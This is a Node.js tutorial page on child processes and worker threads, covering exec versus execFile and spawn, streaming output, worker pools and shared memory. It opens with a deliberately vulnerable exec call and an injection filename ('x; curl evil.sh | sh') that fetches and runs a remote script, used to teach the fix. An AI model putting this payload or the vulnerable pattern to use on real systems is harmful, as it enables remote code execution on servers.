---
title: Child processes and worker threads
summary: >-
  Running work outside the main thread: exec versus execFile and spawn
  (and the shell injection that exec invites), streaming output, worker
  threads for CPU-heavy JavaScript, message passing and transferable
  memory, worker pools, and choosing between workers, processes and
  cluster.
status: published
updated: '2026-12-06'
level: intermediate
---

# Child processes and worker threads

A service generates thumbnails by calling ImageMagick with the uploaded file's name:

```js
exec(`convert ${filename} -resize 200x200 thumb.png`);
```

Someone uploads a file named `x; curl evil.sh | sh`. `exec` runs its command through a **shell**, so the `;` ends one command and starts another. Run with `echo` in place of `convert`, the name `x; echo INJECTED` prints two lines: `x`, then `INJECTED`. That's arbitrary code execution on your server.

`execFile` runs the program directly, with arguments passed as an array that is never parsed by a shell:

```js
await execFile("convert", [filename, "-resize", "200x200", "thumb.png"]);
// echo with the same name prints, literally: x; echo INJECTED
```

Starting other programs, and running your own code in parallel, are two different needs. Node has a tool for each.

## Running other programs: child_process

| Function | Shell? | Output | Use for |
|---|---|---|---|
| `execFile(file, args)` | No | Buffered, returned at the end | Short commands with small output |
| `spawn(cmd, args)` | No (unless `shell: true`) | Streamed (`stdout`/`stderr` are streams) | Long-running commands, large output |
| `exec(command)` | **Yes** | Buffered | Only fixed command strings with no user input |
| `fork(modulePath)` | No | IPC channel to a Node child | Running another Node script with messages |

```js
import { spawn } from "node:child_process";

const ffmpeg = spawn("ffmpeg", ["-i", input, "-f", "mp3", "pipe:1"]);
await pipeline(ffmpeg.stdout, createWriteStream(output));
const [code] = await once(ffmpeg, "close");
if (code !== 0) throw new Error(`ffmpeg exited with ${code}`);
```

- Check the exit code: a failing child doesn't throw by itself. Promisified `execFile` rejects on a non-zero exit.
- Buffered functions have a `maxBuffer` (1 MB by default); bigger output errors out. Use `spawn` for large output.
- Pass `{ signal }` or `timeout` so a hung child doesn't hang your request, and handle the `error` event (a missing executable emits `ENOENT` there).
- The `*Sync` variants block the event loop; fine in scripts, never in servers.

## Running JavaScript in parallel: worker threads

CPU-heavy JavaScript blocks the event loop ([event loop](/learn/nodejs/event-loop-internals)). A **worker thread** runs JavaScript on another thread, with its own V8 isolate and event loop:

```js
// main.js
import { Worker } from "node:worker_threads";

function runWorker(data) {
  return new Promise((resolve, reject) => {
    const w = new Worker(new URL("./hash-worker.js", import.meta.url), { workerData: data });
    w.once("message", resolve);
    w.once("error", reject);
  });
}

// hash-worker.js
import { parentPort, workerData } from "node:worker_threads";
parentPort.postMessage(expensiveComputation(workerData));
```

Summing 100 million numbers in a worker took about 800 ms, all of it off the main thread, so requests kept flowing meanwhile.

### Sharing data

Workers don't share variables. Messages are copied with the structured clone algorithm, which is fine for small data and expensive for large data. Two ways to avoid the copy:

- **Transfer** an `ArrayBuffer` (`postMessage(buf, [buf])`): ownership moves to the worker, and the sender's copy becomes unusable.
- **Share** a `SharedArrayBuffer`, coordinating access with `Atomics`. Powerful, and easy to get wrong.

### Pools

Starting a worker costs tens of milliseconds and some memory. For repeated jobs, keep a **pool** of long-lived workers sized to `os.availableParallelism()` and hand them tasks; the `piscina` library does this well.

## Choosing

![Flowchart: to run another program use child_process; to run CPU-heavy JavaScript in parallel use worker_threads; for I/O-bound work stay on the event loop, since it already runs I/O concurrently](/diagrams/nodejs/child-processes-workers.svg)

| Need | Use |
|---|---|
| Run another program (ffmpeg, git, ImageMagick) | `execFile` / `spawn` |
| CPU-heavy JavaScript (parsing, image processing in JS, crypto in JS) | Worker threads, in a pool |
| Use every core for an HTTP server | `cluster`, or several processes behind a load balancer ([clustering](/learn/nodejs/clustering-load-balancing)) |
| Isolate untrusted or crash-prone code | A child process (a crash can't take down the parent) |
| I/O-heavy work (database, HTTP calls) | Neither: the event loop already handles it |

Workers don't make I/O faster; they help only with CPU. And many CPU-heavy tasks are better handled by a native library (`sharp` for images) or a separate service.

## Questions interviewers ask

- **Why is `exec` with user input dangerous?** It runs through a shell, so metacharacters like `;` and `|` inject commands.
- **`exec` versus `execFile` versus `spawn`?** `exec` uses a shell and buffers; `execFile` runs directly and buffers; `spawn` runs directly and streams.
- **When do worker threads help?** For CPU-bound JavaScript that would block the event loop; not for I/O.
- **How do workers share data?** Messages are copied by structured clone; `ArrayBuffer`s can be transferred, `SharedArrayBuffer`s shared.
- **Why use a worker pool?** Starting workers is expensive; a pool reuses them and caps parallelism at the core count.
- **Worker threads versus cluster?** Workers parallelise CPU work inside one process; cluster runs several processes to serve traffic on all cores.
